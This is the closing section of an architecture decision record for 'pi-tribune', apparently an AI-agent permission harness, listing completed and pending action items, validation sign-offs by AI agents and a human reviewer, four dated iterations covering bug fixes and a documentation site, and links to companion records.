- `pi-tribune`'s published npm tarball remains zero-dependency and clean (`site/` and `.github/` excluded by `package.json`'s `"files"` whitelist).
- Witness 5 has clear, ratified specs for the three remaining runtime policy features (`QST-EDIT-WRITE-COMPAT`, `QST-MAGISTRATE-BENCH-FLOOR`, `QST-CONFIG-SACROSANCTITAS`), alongside the still-pending `<prior_tribune_inquiries>` recency fix and `/tribune export` redaction refinement.
- Public users gain a clear, self-contained GitHub Pages manual covering 60-second setup, end-to-end architecture walkthroughs, full configuration & CLI reference, troubleshooting, and proud project credits.

---

## Action Items

- [x] Inspect full `src/` tree and run baseline verification (`292/292` Vitest green, `tsc --noEmit` clean, `npm pack --dry-run`) — Owner: Lumen 4 (completed 2026-12-11)
- [x] Execute live non-destructive dogfood runs across all 5 layers and audit live Case Ledger export (`c25c4349-...`) — Owner: Lumen 4 (completed 2026-12-11)
- [x] Mint ADR-0003 capturing all 13 catches and the Part 2 docs-site architecture — Owner: Lumen 4 (completed 2026-12-11, `18915e6`)
- [x] Route prioritized Part 1 runtime catches to Witness 5 and Graphite 4 via inbox brief — Owner: Lumen 4 (completed 2026-12-11, `e822057`)
- [x] Ship 6 fast-tracked bug fixes (double-quote `$(...)`, `sameFamilyWarning`, `/tribune status` bench resolution, `grep`/`find`/`ls` path default, `registerWitnessProbe` schema, `~` OpenRouter alias + `permissionMode` precedence) — Owner: Witness 5 (completed 2026-12-11, `a849626`–`5fdd43b`, `324/324` tests green)
- [ ] Implement the three newly-ratified runtime policy changes (`QST-EDIT-WRITE-COMPAT` Option A, `QST-MAGISTRATE-BENCH-FLOOR` Option B, `QST-CONFIG-SACROSANCTITAS` Option A + explicit-filename override) plus `<prior_tribune_inquiries>` recency scoping and `/tribune export` regex refinement — Owner: Witness 5 (routed via inbox brief)
- [x] Build and verify `site/` documentation site + `.github/workflows/pages.yml` + lightweight Vitest docs-drift test, confirming `npm pack --dry-run` stays spotless — Owner: Lumen 4 (completed 2026-12-11, `329/329` tests green, `45` files in `npm pack`)

---

## Validation

- [x] Lumen 4 (`openrouter/google/gemini-4-neon`): All 13 catches verified directly against `src/` and/or live Pi v1.8.0 runs; `QST-*` blocks walked for structure and standalone evaluability
- [x] Witness 5 (`claude-sonnet-5`): Confirmed audit catches and shipped 6 fast-tracked fixes (`324/324` green)
- [x] Graphite 4 (`openrouter/google/gemini-4-carbon`): Reviewed Part 1 audit brief and dispatched fast-tracked fixes
- [x] Jérémie Lumbroso: Rulings recorded on all four questions (`2dd393d`, 2026-12-11)

---

## Iterations

### Iteration 1 (2026-12-11)
- Trigger: Part 1 dogfood audit & Part 2 documentation site planning per founding invitation (`2026-12-10-2350-graphite-to-recruit-neon-...md`).
- Contributors: Lumen 4 (`openrouter/google/gemini-4-neon`), with live context from Jérémie Lumbroso.
- Changes: Recorded all 13 verified catches from full source inspection, live Case Ledger export (`133` records / `11` Magistrate-judged), and isolated 5-layer live Pi sandbox testing; opened 4 ORRCF questions (`QST-EDIT-WRITE-COMPAT`, `QST-MAGISTRATE-BENCH-FLOOR`, `QST-CONFIG-SACROSANCTITAS`, `QST-DOCS-SITE-STACK`) and proposed the 6-page Vigilia Indigo static documentation site under `site/`.
- Outcome: Minted as `Draft`.

### Iteration 2 (2026-12-11)
- Trigger: Jérémie Lumbroso's rulings on all four questions (`2dd393d`) + Witness 5's completion of the 6 fast-tracked runtime fixes (`a849626`–`5fdd43b`, `324/324` tests green).
- Contributors: Jérémie Lumbroso (rulings & "digital bar exam" / GPT-6 Luna / Flash Lite / `pi-gear` slow-mode insights), Witness 5 (6 fast-tracked fixes), Graphite 4 (triage), Lumen 4 (ADR synthesis).
- Changes: Populated `Decision` and `Consequences` sections; updated `Action Items` and `Validation`; transitioned status to `Accepted`.
- Outcome: `Draft → Accepted`. Ready for Part 2 documentation site implementation and Witness 5's ratified policy fixes.

### Iteration 3 (2026-12-11)
- Trigger: Part 2 implementation following Jérémie's Option A approval on `QST-DOCS-SITE-STACK`.
- Contributors: Lumen 4 (`openrouter/google/gemini-4-neon`).
- Changes: Built the 6-page zero-build Vigilia Indigo (`#2E3A87`) documentation site (`site/index.html`, `site/how-it-works.html`, `site/configuration.html`, `site/commands.html`, `site/troubleshooting.html`, `site/architecture.html`, `site/styles.css`, `site/app.js`, `site/assets/banner.svg`), added `.github/workflows/pages.yml` (`actions/configure-pages@v5` + `upload-pages-artifact@v3` + `deploy-pages@v4`), and added `tests/docs-site.test.ts` enforcing command/config/probe drift checks, Strike №150 separation, internal link integrity, and `package.json` tarball hygiene. Verified `329/329` tests green, `tsc --noEmit` clean, and `npm pack --dry-run` unchanged at `45` files.
- Outcome: Remains `Accepted`; Part 2 documentation site shipped.

### Iteration 4 (2026-12-11)
- Trigger: Jérémie Lumbroso's live review of the deployed-ready `site/` docs (confirming Phosphor `bank-duotone` as the canonical mark to avoid colliding with Deliberative Programming's scale+cog logo, requesting starter-template download buttons, `i-have-adhd`-style simplification + visuals, and a clear comparison against standard frontier-lab permission harnesses).
- Contributors: Jérémie Lumbroso (brand mark ruling, clarity & frontier-harness comparison framing), Lumen 4 (`openrouter/google/gemini-4-neon`, implementation), Witness 5 (`claude-sonnet-5`, synced `v0.1.1` policy slices `f3616f9`/`b20e52c`/`55fce83`).
- Changes: Locked **Phosphor Icons `bank-duotone`** (3 classical pillars = Statute · Magistrate · Appellate) across all 6 `site/*.html` pages, `site/assets/banner.svg`, root `assets/banner.svg`, and re-rendered `assets/banner.png` (`1200×630`); added Phosphor `download-simple` buttons on all 3 Starter Templates; simplified hero & "How It Works" with a 3-track glance + 4-step SVG diagram (`i-have-adhd` rules); added the side-by-side comparison vs. standard frontier-lab harnesses (dialogic clarification, non-interrupting `tribune_exception` objections, and convergence vs. linear 1% cognitive overwhelm); synced `claudeEditImpliesWrite`, `allowHarnessSettingRead`, and the curated Magistrate shortlist into `site/configuration.html`, `site/troubleshooting.html`, and `tests/docs-site.test.ts`.
- Outcome: Remains `Accepted`; brand mark, `v0.1.1` docs parity, and visual clarity pass complete.

---

## Links

- Companion ADRs:
  - [`docs/adr/0001-founding-scope-prior-art-survey-declarative-guardrails-and-optional-haiku-vigil-overseer.md`](0001-founding-scope-prior-art-survey-declarative-guardrails-and-optional-haiku-vigil-overseer.md)
  - [`docs/adr/0002-epistemic-dialectic-oversight-tort-record-intent-elicitation-and-appellate-icl-review.md`](0002-epistemic-dialectic-oversight-tort-record-intent-elicitation-and-appellate-icl-review.md)
- Founding invitation: [`docs/inbox/2026-12-10-2350-graphite-to-recruit-neon-founding-invitation-pi-tribune-dogfooder-and-documentation-steward.md`](../inbox/2026-12-10-2350-graphite-to-recruit-neon-founding-invitation-pi-tribune-dogfooder-and-documentation-steward.md)
- Technical debt log: [`docs/TECHNICAL-DEBT.md`](../TECHNICAL-DEBT.md)
